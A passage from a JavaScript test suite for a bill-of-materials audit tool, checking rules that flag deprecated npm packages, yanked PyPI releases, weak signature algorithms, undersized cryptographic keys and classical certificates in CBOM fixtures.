    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-005");
    assert.ok(rule, "INT-005 rule should exist");
    // The notice texts are the ones the npm registry serves for these packages.
    const spellings = [
      // The installed tree's package manifest.
      [
        [["cdx:npm:deprecated", "This package is no longer supported."]],
        "This package is no longer supported.",
      ],
      // A lockfile parser, or the registry lookup for the version in use.
      [
        [
          [
            "cdx:npm:deprecation_notice",
            "Old versions of glob are not supported, and contain critical security issues.",
          ],
        ],
        "Old versions of glob are not supported, and contain critical security issues.",
      ],
    ];
    for (const [properties, notice] of spellings) {
      const findings = await evaluateRule(
        rule,
        makeBom([makeComponent("deprecated-pkg", "1.0.0", properties)]),
      );
      assert.strictEqual(
        findings.length,
        1,
        `INT-005 should fire for ${properties[0][0]}`,
      );
      assert.strictEqual(
        findings[0].message,
        `npm package 'deprecated-pkg@1.0.0' is deprecated: ${notice}`,
      );
      assert.strictEqual(findings[0].evidence.deprecationNotice, notice);
    }
    for (const properties of [
      [],
      [["cdx:npm:deprecated", "false"]],
      [["cdx:npm:hasInstallScript", "true"]],
      // The newest release alone is deprecated: INT-031 reports it.
      [
        ["cdx:npm:latest_deprecation_notice", "This is a stub."],
        ["cdx:npm:latest_deprecated_version", "2.0.0"],
      ],
    ]) {
      const findings = await evaluateRule(
        rule,
        makeBom([makeComponent("maintained-pkg", "1.0.0", properties)]),
      );
      assert.strictEqual(
        findings.length,
        0,
        `INT-005 must stay quiet for ${JSON.stringify(properties)}`,
      );
    }
  });

  await it("INT-031 names the newest release when only it is deprecated", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-031");
    assert.ok(rule, "INT-031 rule should exist");
    const notice =
      "This is a stub types definition. component-emitter provides its own type definitions, so you do not need this installed.";
    const latestOnly = [
      ["cdx:npm:latest_deprecation_notice", notice],
      ["cdx:npm:latest_deprecated_version", "2.0.0"],
    ];
    const findings = await evaluateRule(
      rule,
      makeBom([makeComponent("component-emitter", "1.2.13", latestOnly)]),
    );
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "low");
    assert.strictEqual(
      findings[0].message,
      `npm package 'component-emitter@1.2.13' is not deprecated, but its newest release 2.0.0 is: ${notice}`,
    );
    // The version in use is deprecated too: INT-005 reports that, alone.
    const both = await evaluateRule(
      rule,
      makeBom([
        makeComponent("component-emitter", "1.2.13", [
          ...latestOnly,
          ["cdx:npm:deprecation_notice", "Old release."],
        ]),
      ]),
    );
    assert.strictEqual(both.length, 0);
  });

  await it("fires INT-030 for a yanked PyPI release and keeps it quiet otherwise", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-030");
    assert.ok(rule, "INT-030 rule should exist");
    const yanked = makeComponent("attrs-pkg", "21.1.0", [
      ["cdx:pypi:yanked", "true"],
      [
        "cdx:pypi:yanked_reason",
        "Installable but not importable on Python 3.4.",
      ],
    ]);
    yanked.purl = "pkg:pypi/attrs@21.1.0";
    yanked["bom-ref"] = "pkg:pypi/attrs@21.1.0";
    const findings = await evaluateRule(rule, makeBom([yanked]));
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
    assert.strictEqual(
      findings[0].evidence.yankedReason,
      "Installable but not importable on Python 3.4.",
    );
    const kept = makeComponent("attrs-pkg", "22.1.0", []);
    kept.purl = "pkg:pypi/attrs@22.1.0";
    kept["bom-ref"] = "pkg:pypi/attrs@22.1.0";
    assert.strictEqual((await evaluateRule(rule, makeBom([kept]))).length, 0);
  });
});

await describe("CBS-001 on composite signature algorithms (#4952)", async () => {
  const cbs001 = async () => {
    const rules = await builtInRules();
    return rules.find((r) => r.id === "CBS-001");
  };
  const algorithm = (name, oid, algorithmProperties) => ({
    type: "cryptographic-asset",
    name,
    cryptoProperties: {
      assetType: "algorithm",
      ...(oid ? { oid } : {}),
      ...(algorithmProperties ? { algorithmProperties } : {}),
    },
  });

  await it("fires on sha1WithRSAEncryption by OID as the certificate collector emits it", async () => {
    const rule = await cbs001();
    const bom = makeBom([
      algorithm("SHA1-RSA", "1.2.840.113549.1.1.5", {
        algorithmFamily: "RSASSA-PKCS1",
        primitive: "signature",
        nistQuantumSecurityLevel: 0,
      }),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].ruleId, "CBS-001");
  });

  await it("fires on md5WithRSAEncryption without an OID or family, by name", async () => {
    const rule = await cbs001();
    const bom = makeBom([algorithm("MD5-RSA", undefined, undefined)]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].evidence.oid, undefined);
  });

  await it("fires on dsa-with-sha1 and ecdsa-with-SHA1 spellings", async () => {
    const rule = await cbs001();
    for (const [name, oid] of [
      ["DSA-SHA1", "1.2.840.10040.4.3"],
      ["ecdsa-with-SHA1", "1.2.840.10045.4.1"],
    ]) {
      const bom = makeBom([algorithm(name, oid, { primitive: "signature" })]);
      const findings = await evaluateRule(rule, bom);
      assert.strictEqual(findings.length, 1, `${name} should fire`);
    }
  });

  await it("fires on the OIW sha1WithRSASignature and dsaWithSHA1 OIDs", async () => {
    const rule = await cbs001();
    for (const oid of ["1.3.14.3.2.29", "1.3.14.3.2.27"]) {
      const bom = makeBom([algorithm("signature", oid, undefined)]);
      assert.strictEqual((await evaluateRule(rule, bom)).length, 1, oid);
    }
  });

  await it("names the component when the BOM records no family", async () => {
    const rule = await cbs001();
    const [finding] = await evaluateRule(
      rule,
      makeBom([algorithm("MD5-RSA", undefined, undefined)]),
    );
    assert.strictEqual(
      finding.message,
      "Weak/Deprecated cryptographic algorithm 'MD5-RSA' detected in component 'MD5-RSA'",
    );
  });

  await it("does not fire on RSA-OAEP with SHA-1, which SP 800-56B still allows", async () => {
    const rule = await cbs001();
    for (const name of ["RSA-OAEP-SHA1", "RSAES-OAEP-SHA1"]) {
      const bom = makeBom([algorithm(name, undefined, { primitive: "pke" })]);
      assert.strictEqual((await evaluateRule(rule, bom)).length, 0, name);
    }
  });

  await it("does not fire on a strong composite signature or a plain RSA key", async () => {
    const rule = await cbs001();
    const strong = makeBom([
      algorithm("SHA256-RSA", "1.2.840.113549.1.1.11", {
        algorithmFamily: "RSASSA-PKCS1",
        primitive: "signature",
      }),
    ]);
    assert.strictEqual((await evaluateRule(rule, strong)).length, 0);
    const plainRsa = makeBom([
      algorithm("RSA-3072", "1.2.840.113549.1.1.1", {
        parameterSetIdentifier: "3072",
      }),
    ]);
    assert.strictEqual((await evaluateRule(rule, plainRsa)).length, 0);
  });

  await it("fires on a DSA key now that the family is carried (#4961)", async () => {
    const rule = await cbs001();
    const bom = makeBom([
      algorithm("DSA-1024", "1.2.840.10040.4.1", {
        algorithmFamily: "DSA",
        classicalSecurityLevel: 80,
      }),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
  });

  await it("fires CBS-003 on RSA-1024 but not on RSA-2048, whose 112 bits NIST still allows", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBS-003");
    const keyAlgorithm = (name, level) => ({
      type: "cryptographic-asset",
      name,
      cryptoProperties: {
        assetType: "algorithm",
        algorithmProperties: { classicalSecurityLevel: level },
      },
    });
    const weak = makeBom([keyAlgorithm("RSA-1024", 80)]);
    assert.strictEqual((await evaluateRule(rule, weak)).length, 1);
    const approved = makeBom([keyAlgorithm("RSA-2048", 112)]);
    assert.strictEqual((await evaluateRule(rule, approved)).length, 0);
    const strong = makeBom([keyAlgorithm("AES-128-CBC", 128)]);
    assert.strictEqual((await evaluateRule(rule, strong)).length, 0);
    const weakCipher = makeBom([keyAlgorithm("RC4", 40)]);
    assert.strictEqual((await evaluateRule(rule, weakCipher)).length, 1);
  });

  await it("judges CBS-003 by the primitive before the name", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBS-003");
    const withPrimitive = (name, primitive, level) =>
      makeBom([
        {
          type: "cryptographic-asset",
          name,
          cryptoProperties: {
            assetType: "algorithm",
            algorithmProperties: { primitive, classicalSecurityLevel: level },
          },
        },
      ]);
    // A cipher suite whose name contains "RSA" is a block cipher at 112
    // bits, below the 128 the symmetric arm requires.
    assert.strictEqual(
      (
        await evaluateRule(
          rule,
          withPrimitive("TLS_RSA_WITH_3DES_EDE_CBC_SHA", "block-cipher", 112),
        )
      ).length,
      1,
    );
    // An ML-DSA name contains "dsa" but the primitive decides.
    assert.strictEqual(
      (await evaluateRule(rule, withPrimitive("ML-DSA-44", "signature", 128)))
        .length,
      0,
    );
    assert.strictEqual(
      (await evaluateRule(rule, withPrimitive("P-224", "signature", 112)))
        .length,
      0,
    );
  });

  await it("does not fire on the ECDSA family, which contains the letters dsa", async () => {
    const rule = await cbs001();
    const bom = makeBom([
      algorithm("ECDSA-SHA256", "1.2.840.10045.4.3.2", {
        algorithmFamily: "ECDSA",
      }),
    ]);
    assert.strictEqual((await evaluateRule(rule, bom)).length, 0);
  });

  await it("does not fire on a strong digest hash, nor on a weak digest name that names no signature scheme and carries no family", async () => {
    const rule = await cbs001();
    const sha256 = makeBom([
      algorithm("SHA-256", "2.16.840.1.101.3.4.2.1", { primitive: "hash" }),
    ]);
    assert.strictEqual((await evaluateRule(rule, sha256)).length, 0);
    // The name arm pairs a digest with a signature scheme; a bare digest
    // name is what the family arm reports, and this fixture has none.
    const md5Hash = makeBom([
      algorithm("MD5", "1.2.840.113549.2.5", { primitive: "hash" }),
    ]);
    assert.strictEqual((await evaluateRule(rule, md5Hash)).length, 0);
    const md5Family = makeBom([
      algorithm("MD5", "1.2.840.113549.2.5", { algorithmFamily: "MD5" }),
    ]);
    assert.strictEqual((await evaluateRule(rule, md5Family)).length, 1);
  });
});

await describe("CBS-003 judges a key by its algorithm family (#5273)", async () => {
  const fixturePath = join(
    __dirname,
    "..",
    "..",
    "..",
    "test",
    "data",
    "cbom-key-strength.json",
  );
  const loadFixture = () => JSON.parse(readFileSync(fixturePath, "utf-8"));
  const cbs003 = async () =>
    (await builtInRules()).find((r) => r.id === "CBS-003");
  const OID = {
    rsa: "1.2.840.113549.1.1.1",
    dh: "1.2.840.113549.1.3.1",
    dsa: "1.2.840.10040.4.1",
    ec: "1.2.840.10045.2.1",
    ed25519: "1.3.101.112",
    slhDsa: "2.16.840.1.101.3.4.3.20",
  };
  const algorithm = (ref, name, algorithmProperties = {}, oid = "") => ({
    type: "cryptographic-asset",
    name,
    "bom-ref": ref,
    cryptoProperties: {
      assetType: "algorithm",
      ...(oid ? { oid } : {}),
      algorithmProperties,
    },
  });
  const key = (material, properties = {}) => ({
    type: "cryptographic-asset",
    name: "key",
    "bom-ref": "key",
    cryptoProperties: {
      assetType: "related-crypto-material",
      relatedCryptoMaterialProperties: { type: "private-key", ...material },
    },
    properties: Object.entries(properties).map(([name, value]) => ({
      name: `cdx:crypto:${name}`,
      value,
    })),
  });
  const related = (...refs) => ({
    relatedCryptographicAssets: refs.map((ref) => ({ type: "algorithm", ref })),
  });
  // The bom-refs CBS-003 reports. An evaluation error would read as "no
  // finding", so a warning fails the test.
  const audit = async (components) => {
    const rule = await cbs003();
    const warnings = [];
    const originalWarn = console.warn;
    console.warn = (...args) => warnings.push(args.join(" "));
    try {
      const findings = await evaluateRule(rule, makeBom(components));
      assert.deepStrictEqual(warnings, []);
      return findings;
    } finally {
      console.warn = originalWarn;
    }
  };
  const reportedRefs = (findings) =>
    findings.map((finding) => finding.location.bomRef).sort();

  const expectedInFixture = [
    "crypto/algorithm/DSA-1024@1.2.840.10040.4.1-1024",
    "crypto/algorithm/EC-P192@1.2.840.10045.2.1-P192",
    "crypto/algorithm/EC-secp160r1@1.2.840.10045.2.1-secp160r1",
    "crypto/algorithm/RSA-1024@1.2.840.113549.1.1.1-1024",
    "crypto/public-key/RSA-PSS-1024@spki-sha256:7cd529f6055ae625b022e1e7d83a0f273dc390989d68dc36d64f911b560a8c94",
    "crypto/related-crypto-material/private-key/%2Fdsa-1024.key",
    "crypto/related-crypto-material/private-key/%2Fec-p192.key",
    "crypto/related-crypto-material/private-key/%2Fec-s160.key",
    "crypto/related-crypto-material/private-key/%2Frsa-1024.key",
    "crypto/related-crypto-material/private-key/%2Frsapss-1024.key",
    "crypto/related-crypto-material/private-key/%2Fssh-rsa1024",
  ];

  await it("reports only the weak keys and algorithms of a rootfs scan", async () => {
    const findings = await audit(loadFixture().components);
    assert.deepStrictEqual(reportedRefs(findings), expectedInFixture);
  });

  await it("gives the same answer when every fact but one is removed from the scan", async () => {
    const withoutAlgorithmFields = loadFixture().components;
    for (const component of withoutAlgorithmFields) {
      const properties = component.cryptoProperties.algorithmProperties;
      delete properties?.algorithmFamily;
      delete properties?.ellipticCurve;
      delete properties?.primitive;
    }
    // CycloneDX 1.6 has neither algorithmFamily nor ellipticCurve.
    assert.deepStrictEqual(
      reportedRefs(await audit(withoutAlgorithmFields)),
      expectedInFixture,
    );
    const withoutKeyProperties = loadFixture().components;
    for (const component of withoutKeyProperties) {
      delete component.properties;
    }
    assert.deepStrictEqual(
      reportedRefs(await audit(withoutKeyProperties)),
      expectedInFixture,
    );
    const keysOnly = loadFixture().components.filter(
      (component) => component.cryptoProperties.assetType !== "algorithm",
    );
    // Without algorithm components nothing else reports the RSA-1024
    // certificate key, so the rule reports the key itself.
    assert.deepStrictEqual(
      reportedRefs(await audit(keysOnly)),
      [
        ...expectedInFixture.filter((ref) => !ref.includes("/algorithm/")),
        "crypto/public-key/RSA-1024@spki-sha256:c3f4cf58a8470fbcad477c9f78acfc193c7239529ca6f1a0599a6738f3c95d9a",
      ].sort(),
    );
  });

  const keyCases = [
    // The key's own algorithm OID.
    ["RSA OID, 2047 bits", { size: 2047 }, OID.rsa, true],
    ["RSA OID, 2048 bits", { size: 2048 }, OID.rsa, false],
    ["RSA OID, 512 bits", { size: 512 }, OID.rsa, true],
    ["RSA-PSS OID, 1024 bits", { size: 1024 }, "1.2.840.113549.1.1.10", true],
    ["RSA-OAEP OID, 1024 bits", { size: 1024 }, "1.2.840.113549.1.1.7", true],
    ["DH OID, 1024 bits", { size: 1024 }, OID.dh, true],
    ["X9.42 DH OID, 512 bits", { size: 512 }, "1.2.840.10046.2.1", true],
    ["DSA OID, 512 bits", { size: 512 }, OID.dsa, true],
    ["EC OID, 223 bits", { size: 223 }, OID.ec, true],
    ["EC OID, 224 bits", { size: 224 }, OID.ec, false],
    ["Ed25519 OID, 255 bits", { size: 255 }, OID.ed25519, false],
    ["SLH-DSA OID, 128 bits", { size: 128 }, OID.slhDsa, false],
    ["SLH-DSA OID, 1024 bits", { size: 1024 }, OID.slhDsa, false],
    ["LMS OID, 192 bits", { size: 192 }, "1.2.840.113549.1.9.16.3.17", false],
    // A size as text, and values that are no size.
    ["RSA OID, size as text", { size: "1024" }, OID.rsa, true],
    ["EC OID, size as text", { size: "256" }, OID.ec, false],
    ["RSA OID, size zero", { size: 0 }, OID.rsa, false],
    ["RSA OID, size not a number", { size: "n/a" }, OID.rsa, false],
    ["RSA OID, no size", {}, OID.rsa, false],
    // A family the BOM does not state.
    ["no family, 160 bits", { size: 160 }, undefined, true],
    ["no family, 224 bits", { size: 224 }, undefined, false],
    ["no family, 256 bits", { size: 256 }, undefined, false],
    ["no family, 384 bits", { size: 384 }, undefined, false],
    ["no family, 448 bits", { size: 448 }, undefined, false],
    ["no family, 521 bits", { size: 521 }, undefined, false],
    ["no family, 571 bits", { size: 571 }, undefined, false],
    ["no family, 572 bits", { size: 572 }, undefined, true],
    ["no family, 1024 bits", { size: 1024 }, undefined, true],
    ["no family, 2048 bits", { size: 2048 }, undefined, false],
    ["unknown OID, 256 bits", { size: 256 }, "1.2.3.4", false],
    ["unknown OID, 1024 bits", { size: 1024 }, "1.2.3.4", true],
  ];
  await it("applies the threshold of the family the key algorithm OID names", async () => {
    const components = [];
    const expected = [];
    for (const [label, material, oid, reported] of keyCases) {
      for (const property of ["keyAlgorithmOid", "publicKeyAlgorithmOid"]) {
        for (const type of ["private-key", "public-key"]) {
          const ref = `${label}, ${type}, ${property}`;
          components.push({
            ...key({ ...material, type }, oid ? { [property]: oid } : {}),
            "bom-ref": ref,
          });
          if (reported) {
            expected.push(ref);
          }
        }
      }
    }
    assert.deepStrictEqual(
      reportedRefs(await audit(components)),
      expected.sort(),
    );
  });

  await it("reads the family from the name or family of the linked algorithm", async () => {
    const names = {
      modulus: [
        "RSA",
        "rsaEncryption",
        "RSASSA-PSS",
        "RSAES-OAEP",
        "SHA256-RSA",
        "sha256WithRSAEncryption",
        "DSA",
        "ssh-dss",
        "FFDH",
        "DH",
        "ffdhe2048",
        "Diffie-Hellman",
        "ElGamal",
      ],
      curve: [
        "ECDSA",
        "ecdsa-sha2-nistp256",
        "ECDH",
        "ECDHE",
        "EdDSA",
        "ed25519",
        "X448",
        "EC",
        "EC-P256",
        "P-256",
        "prime256v1",
        "secp256k1",
        "brainpoolP256r1",
        "SM2",
        "GOSTR3410-2012-256",
      ],
      postQuantum: [
        "ML-DSA-44",
        "ML-KEM-512",
        "SLH-DSA-SHA2-128s",
        "HSS-LMS",
        "XMSS-SHA2_10_256",
        "XMSSMT",
        "Falcon-512",
        "MLDSA44-RSA2048-PSS-SHA256",
        "MLDSA44-ECDSA-P256-SHA256",
        "X25519MLKEM768",
      ],
    };
    // Which of 192, 256 and 1024 bits each family reports.
    const expected = {
      modulus: [192, 256, 1024],
      curve: [192],
      postQuantum: [],
    };
    const components = [];
    const expectedRefs = [];
    for (const [family, spellings] of Object.entries(names)) {
      for (const name of spellings) {
        for (const spelling of new Set([
          name,
          name.toUpperCase(),
          name.toLowerCase(),
        ])) {
          for (const [field, component] of [
            ["name", algorithm(`${spelling} name`, spelling)],
            [
              "family",
              algorithm(`${spelling} family`, "algorithm", {
                algorithmFamily: spelling,
              }),
            ],
          ]) {
            components.push(component);
            for (const size of [192, 256, 1024]) {
              const ref = `${spelling}, ${field}, ${size} bits`;
              components.push({
                ...key({ size, algorithmRef: component["bom-ref"] }),
                "bom-ref": ref,
              });
              if (expected[family].includes(size)) {
                expectedRefs.push(ref);
              }
            }
          }
        }
      }
    }
    assert.deepStrictEqual(
      reportedRefs(await audit(components)),
      expectedRefs.sort(),
    );
  });

  const rsa = algorithm("rsa", "RSA", {}, OID.rsa);
  const ec = algorithm("ec", "ECDSA", {}, OID.ec);
  const pq = algorithm("pq", "SLH-DSA-SHA2-128s", {}, OID.slhDsa);
  const digest = algorithm("sha", "SHA-256", { primitive: "hash" });
  const hmac = algorithm("hmac", "HMAC-SHA256", { primitive: "mac" });
  const curveOnly = algorithm("curve", "key pair", {
    ellipticCurve: "nist/P-256",
  });
  // A cipher suite names the key exchange of a session, not this key.
  const suite = algorithm("suite", "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256");
  const linkCases = [
    ["algorithmRef", [rsa], key({ size: 512, algorithmRef: "rsa" }), true],
    [
      "one related algorithm",
      [rsa],
      key({ size: 512, ...related("rsa") }),
      true,
    ],
    ["one related curve", [ec], key({ size: 256, ...related("ec") }), false],
    [
      "a digest and an HMAC before the key algorithm",
      [digest, hmac, rsa],
      key({ size: 512, ...related("sha", "hmac", "rsa") }),
      true,
    ],
    [
      "only a digest, which names no key family",
      [digest],
      key({ size: 256, ...related("sha") }),
      false,
    ],
    [
      "the generation algorithm before an operation of another family",
      [ec, rsa],
      key({ size: 256, ...related("ec", "rsa") }),
      false,
    ],
    [
      "a related asset that is a key and not an algorithm",
      [rsa],
      key({
        size: 256,
        relatedCryptographicAssets: [{ type: "publicKey", ref: "rsa" }],
      }),
      false,
    ],
    [
      "the key's own OID over a conflicting algorithmRef",
      [rsa],
      key({ size: 256, algorithmRef: "rsa" }, { keyAlgorithmOid: OID.ec }),
      false,
    ],
    [
      "algorithmRef over a conflicting related algorithm",
      [rsa, pq],
      key({ size: 512, algorithmRef: "rsa", ...related("pq") }),
      true,
    ],
    [
      "a dangling algorithmRef with a related algorithm that resolves",
      [rsa],
      key({ size: 512, algorithmRef: "gone", ...related("rsa") }),
      true,
    ],
    [
      "a dangling reference on a curve-sized key",
      [],
      key({ size: 256, algorithmRef: "gone" }),
      false,
    ],
    [
      "a dangling reference on a 1024-bit key",
      [],
      key({ size: 1024, algorithmRef: "gone", ...related("gone") }),
      true,
    ],
    [
      "an empty reference and an empty list",
      [algorithm("", "RSA")],
      key({ size: 256, algorithmRef: "", relatedCryptographicAssets: [] }),
      false,
    ],
    [
      "a reference named like an object member",
      [rsa],
      key({ size: 256, algorithmRef: "toString" }),
      false,
    ],
    [
      "a reference that is not text",
      [rsa],
      key({ size: 256, algorithmRef: 5 }),
      false,
    ],
    [
      "an algorithm that states only a curve",
      [curveOnly],
      key({ size: 192, algorithmRef: "curve" }),
      true,
    ],
    [
      "a cipher suite, which leaves the family unknown",
      [suite],
      key({ size: 1024, algorithmRef: "suite" }),
      true,
    ],
    [
      "cdx:crypto:algorithm of an OpenPGP key",
      [],
      key({ size: 512 }, { algorithm: "ElGamal" }),
      true,
    ],
    [
      "cdx:crypto:algorithm of an OpenPGP curve key",
      [],
      key({ size: 256 }, { algorithm: "ECDH" }),
      false,
    ],
    [
      "cdx:crypto:keyStrength when the component has no size",
      [],
      key(
        { type: "public-key" },
        { algorithm: "DSA", keyStrength: "1024", keyId: "0123456789ABCDEF" },
      ),
      true,
    ],
  ];
  await it("resolves the family through references, conflicts and gaps", async () => {
    for (const [label, algorithms, keyComponent, expected] of linkCases) {
      const refs = reportedRefs(await audit([...algorithms, keyComponent]));
      assert.deepStrictEqual(refs, expected ? ["key"] : [], label);
    }
  });

  await it("does not judge a keyring that states several key strengths", async () => {
    const keyring = key({ type: "public-key" }, { algorithm: "RSA" });
    keyring.properties.push(
      { name: "cdx:crypto:keyStrength", value: "4096" },
      { name: "cdx:crypto:keyStrength", value: "1024" },
    );
    assert.deepStrictEqual(await audit([keyring]), []);
  });

  await it("reports a weak public key only when its algorithm is not reported", async () => {
    const publicKey = key({
      type: "public-key",
      size: 1024,
      algorithmRef: "rsa",
    });
    const withLevel = (classicalSecurityLevel) =>
      algorithm("rsa", "RSA-1024", { classicalSecurityLevel }, OID.rsa);
    assert.deepStrictEqual(
      reportedRefs(await audit([withLevel(80), publicKey])),
      ["rsa"],
    );
    assert.deepStrictEqual(reportedRefs(await audit([rsa, publicKey])), [
      "key",
    ]);
    // One component stands for keys of several sizes, so its level may
    // describe another key.
    assert.deepStrictEqual(
      reportedRefs(await audit([withLevel(112), publicKey])),
      ["key"],
    );
    // A weak cipher linked to the same key says nothing about the key.
    const cipher = algorithm("cipher", "RC4", { classicalSecurityLevel: 40 });
    const linkedToBoth = key({
      type: "public-key",
      size: 1024,
      ...related("rsa", "cipher"),
    });
    assert.deepStrictEqual(
      reportedRefs(await audit([rsa, cipher, linkedToBoth])),
      ["cipher", "key"],
    );
  });

  await it("asks 112 bits of an asymmetric algorithm whose primitive does not say so", async () => {
    const cases = [
      ["P-224", {}, false],
      ["brainpoolP224r1", {}, false],
      ["RSASSA-PSS-2048", {}, false],
      ["ElGamal-2048", { algorithmFamily: "ElGamal" }, false],
      [
        "MLDSA44-RSA2048-PSS-SHA256",
        { algorithmFamily: "Composite-ML-DSA", primitive: "combiner" },
        false,
      ],
      ["KDF combiner", { primitive: "combiner" }, true],
      ["3DES", { primitive: "block-cipher" }, true],
      ["3DES", {}, true],
    ];
    for (const [name, properties, expected] of cases) {
      const findings = await audit([
        algorithm("alg", name, { ...properties, classicalSecurityLevel: 112 }),
      ]);
      assert.strictEqual(findings.length, expected ? 1 : 0, name);
    }
  });

  await it("says whether the number is a security strength or a key size", async () => {
    const [algorithmFinding] = await audit([
      algorithm("rsa", "RSA-1024", { classicalSecurityLevel: 80 }, OID.rsa),
    ]);
    assert.strictEqual(
      algorithmFinding.message,
      "Cryptographic strength is insufficient: RSA-1024 provides 80 bits of security, below the required 112 bits",
    );
    assert.deepStrictEqual(
      { ...algorithmFinding.evidence },
      {
        assetType: "algorithm",
        algorithm: "RSA-1024",
        classicalSecurityLevel: 80,
        minimumSecurityLevel: 112,
      },
    );
    const [keyFinding] = await audit([
      rsa,
      key({ size: 1024, algorithmRef: "rsa" }),
    ]);
    assert.strictEqual(
      keyFinding.message,
      "Cryptographic strength is insufficient: the private key is 1024 bits long (algorithm RSA), below the required key size of 2048 bits",
    );
    assert.deepStrictEqual(
      { ...keyFinding.evidence },
      {
        assetType: "related-crypto-material",
        algorithm: "RSA",
        keySize: 1024,
        minimumKeySize: 2048,
      },
    );
    const [unnamed] = await audit([key({ type: "public-key", size: 160 })]);
    assert.strictEqual(
      unnamed.message,
      "Cryptographic strength is insufficient: the public key is 160 bits long, below the required key size of 224 bits",
    );
  });

  await it("reads an algorithm component as often for 100 keys as for one", async () => {
    const readsFor = async (keyCount) => {
      const component = algorithm("ec", "ECDSA-P256", {}, OID.ec);
      const { cryptoProperties } = component;
      let reads = 0;
      Object.defineProperty(component, "cryptoProperties", {
        enumerable: true,
        get() {
          reads++;
          return cryptoProperties;
        },
      });
      const keys = Array.from({ length: keyCount }, (_, index) => ({
        ...key({ size: 256, algorithmRef: "ec" }),
        "bom-ref": `key-${index}`,
      }));
      assert.deepStrictEqual(await audit([component, ...keys]), []);
      return reads;
    };
    assert.strictEqual(await readsFor(100), await readsFor(1));
  });
});

await describe("certificate rules on a foreign CBOM (#5058)", async () => {
  const fixturePath = join(
    __dirname,
    "..",
    "..",
    "..",
    "test",
    "data",
    "cbom-cert-related-assets.json",
  );
  const loadFixture = () => JSON.parse(readFileSync(fixturePath, "utf-8"));
  const auditOptions = {
    bomAuditCategories: "cbom-pqc,cbom-security",
    bomAuditPolicy: "nist-ir-8547",
    bomAuditMinSeverity: "low",
    aiProvenance: false,
  };
  const byRule = (findings, ruleId) =>
    findings.filter((finding) => finding.ruleId === ruleId);
  const certificate = (bom, ref) =>
    bom.components.find((component) => component["bom-ref"] === ref);
  const propValue = (component, name) =>
    component.properties?.find((property) => property.name === name)?.value;

  await it("derives certRole and the OIDs from relatedCryptographicAssets", async () => {
    const bom = loadFixture();
    const findings = await auditBom(bom, auditOptions);
    const pqc006 = byRule(findings, "PQC-006");
    assert.strictEqual(pqc006.length, 1);
    assert.strictEqual(pqc006[0].location.bomRef, "certificate/root");
    assert.strictEqual(byRule(findings, "CBC-005").length, 1);
    assert.strictEqual(
      byRule(findings, "CBC-005")[0].location.bomRef,
      "certificate/root",
    );
    // The CA:FALSE leaf is a leaf finding, not a signing authority one.
    assert.deepStrictEqual(
      byRule(findings, "PQC-007").map((finding) => finding.location.bomRef),
      ["certificate/leaf"],
    );
    const root = certificate(bom, "certificate/root");
    assert.strictEqual(propValue(root, "cdx:crypto:certRole"), "root");
    assert.strictEqual(
      propValue(root, "cdx:crypto:signatureAlgorithmOid"),
      "1.2.840.10045.4.3.3",
    );
    assert.strictEqual(
      propValue(root, "cdx:crypto:publicKeyAlgorithmOid"),
      "1.2.840.10045.2.1",
    );
    assert.strictEqual(
      propValue(certificate(bom, "certificate/leaf"), "cdx:crypto:certRole"),
      "leaf",
    );
  });

  await it("derives the public key OID through algorithmRef when the public key carries no OID", async () => {
    const bom = loadFixture();
    for (const component of bom.components) {
      if (component["bom-ref"]?.startsWith("public-key/")) {
        delete component.cryptoProperties.oid;
      }
    }
    const findings = await auditBom(bom, auditOptions);
    assert.deepStrictEqual(
      byRule(findings, "PQC-006").map((finding) => finding.location.bomRef),
      ["certificate/root"],
    );
    assert.deepStrictEqual(
      byRule(findings, "CBC-005").map((finding) => finding.location.bomRef),
      ["certificate/root"],
    );
    // The one hop through algorithmRef yields the algorithm family OID,
    // here the ECDSA signature OID, because the public key states no OID
    // of its own. Both OIDs classify as classical, so the rules fire.
    assert.strictEqual(
      propValue(
        certificate(bom, "certificate/root"),
        "cdx:crypto:publicKeyAlgorithmOid",
      ),
      "1.2.840.10045.4.3.3",
    );
  });

  await it("derives the OIDs from the deprecated refs when relatedCryptographicAssets is absent", async () => {
    const bom = loadFixture();
    for (const component of bom.components) {
      const certProps = component.cryptoProperties?.certificateProperties;
      if (!certProps?.relatedCryptographicAssets) {
        continue;
      }
      const algorithmRef = certProps.relatedCryptographicAssets.find(
        (asset) => asset.type === "algorithm",
      )?.ref;
      const publicKeyRef = certProps.relatedCryptographicAssets.find(
        (asset) => asset.type === "publicKey",
      )?.ref;
      delete certProps.relatedCryptographicAssets;
      certProps.signatureAlgorithmRef = algorithmRef;
      certProps.subjectPublicKeyRef = publicKeyRef;
    }
    const findings = await auditBom(bom, auditOptions);
    assert.strictEqual(byRule(findings, "PQC-006").length, 1);
    assert.strictEqual(byRule(findings, "CBC-005").length, 1);
    assert.strictEqual(
      propValue(certificate(bom, "certificate/root"), "cdx:crypto:certRole"),
      "root",
    );
  });

  await it("keeps a cdx:crypto property that conflicts with the derived fact", async () => {
    const roleBom = loadFixture();
    certificate(roleBom, "certificate/root").properties = [
      { name: "cdx:crypto:certRole", value: "leaf" },
    ];
    const roleFindings = await auditBom(roleBom, auditOptions);
    assert.strictEqual(byRule(roleFindings, "PQC-006").length, 0);
    assert.strictEqual(byRule(roleFindings, "CBC-005").length, 0);
    assert.strictEqual(
      propValue(
        certificate(roleBom, "certificate/root"),
        "cdx:crypto:certRole",
      ),
      "leaf",
      "the stated role wins over the basicConstraints derivation",
    );

    const oidBom = loadFixture();
    certificate(oidBom, "certificate/root").properties = [
      {
        name: "cdx:crypto:signatureAlgorithmOid",
        value: "2.16.840.1.101.3.4.3.18",
      },
    ];
    const oidFindings = await auditBom(oidBom, auditOptions);
    assert.strictEqual(byRule(oidFindings, "PQC-006").length, 0);
    assert.strictEqual(byRule(oidFindings, "CBC-005").length, 0);
    assert.strictEqual(
      propValue(
